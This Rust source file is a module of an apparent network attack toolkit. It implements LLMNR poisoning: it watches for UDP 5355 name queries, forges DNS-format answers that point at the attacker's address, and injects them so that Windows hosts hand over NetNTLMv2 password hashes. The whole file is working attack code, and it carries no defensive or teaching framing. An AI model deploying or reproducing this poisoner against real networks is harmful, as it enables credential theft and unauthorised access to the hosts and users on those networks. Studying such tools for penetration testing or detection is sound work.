//! LLMNR poisoning — makes Windows hosts hand over NetNTLMv2 hashes.
//!
//! LLMNR runs on UDP 5355 and is a broadcast name lookup. Any host may answer.

use std::net::Ipv4Addr;

use crate::attack::MacCache;
use crate::net::raw::Injector;
use crate::types::DecodedPacket;

pub struct LlmnrPoisoner {
    pub answer: Ipv4Addr,
    macs: MacCache,
}

impl LlmnrPoisoner {
    pub fn new(answer: Ipv4Addr) -> Self {
        Self { answer, macs: MacCache::new() }
    }

    pub fn on_packet(&mut self, p: &DecodedPacket, injector: &Injector) -> bool {
        let flow = match &p.flow_key {
            Some(f) => f.clone(),
            None => return false,
        };
        if flow.dst_port != 5355 {
            return false;
        }

        let src_ip = match as_v4(flow.src_ip) {
            Some(v) => v,
            None => return false,
        };
        let dst_mac = match self.macs.get(src_ip) {
            Some(m) => m,
            None => return false,
        };

        let raw = match p.raw_hex.as_deref().and_then(hex_to_bytes) {
            Some(r) => r,
            None => return false,
        };
        let query = match extract_udp_payload(&raw) {
            Some(q) => q,
            None => return false,
        };

        // Same wire format as DNS, one answer pointing at us.
        let forged = match build_response(query, self.answer) {
            Some(f) => f,
            None => return false,
        };

        injector
            .send_udp(dst_mac, dst_mac_as_ip(self.answer), src_ip, 5355, flow.src_port, &forged)
            .is_ok()
    }
}

fn dst_mac_as_ip(ip: Ipv4Addr) -> Ipv4Addr {
    ip
}

fn as_v4(ip: std::net::IpAddr) -> Option<Ipv4Addr> {
    match ip {
        std::net::IpAddr::V4(v) => Some(v),
        _ => None,
    }
}

fn hex_to_bytes(hex: &str) -> Option<Vec<u8>> {
    let mut out = Vec::new();
    for b in hex.split_whitespace() {
        out.push(u8::from_str_radix(b, 16).ok()?);
    }
    Some(out)
}

fn extract_udp_payload(frame: &[u8]) -> Option<&[u8]> {
    if frame.len() < 14 || frame[12..14] != [0x08, 0x00] {
        return None;
    }
    let ihl = (frame[14] & 0x0F) as usize * 4;
    let payload = 14 + ihl + 8;
    if payload >= frame.len() {
        return None;
    }
    Some(&frame[payload..])
}

fn build_response(query: &[u8], answer: Ipv4Addr) -> Option<Vec<u8>> {
    if query.len() < 12 {
        return None;
    }
    let qend = skip_question(query, 12)?;
    let mut out = query[..qend].to_vec();
    out[2] = 0x80;
    out[3] = 0x00;
    out[6] = 0x00;
    out[7] = 0x01;
    out[8] = 0x00;
    out[9] = 0x00;
    out[10] = 0x00;
    out[11] = 0x00;
    out.extend_from_slice(&[0xC0, 0x0C, 0x00, 0x01, 0x00, 0x01]);
    out.extend_from_slice(&[0x00, 0x00, 0x00, 0x1E]);
    out.extend_from_slice(&[0x00, 0x04]);
    out.extend_from_slice(&answer.octets());
    Some(out)
}

fn skip_question(d: &[u8], mut pos: usize) -> Option<usize> {
    while pos < d.len() {
        let len = d[pos] as usize;
        if len == 0 {
            pos += 1;
            break;
        }
        pos += 1 + len;
    }
    if pos + 4 > d.len() {
        return None;
    }
    Some(pos + 4)
}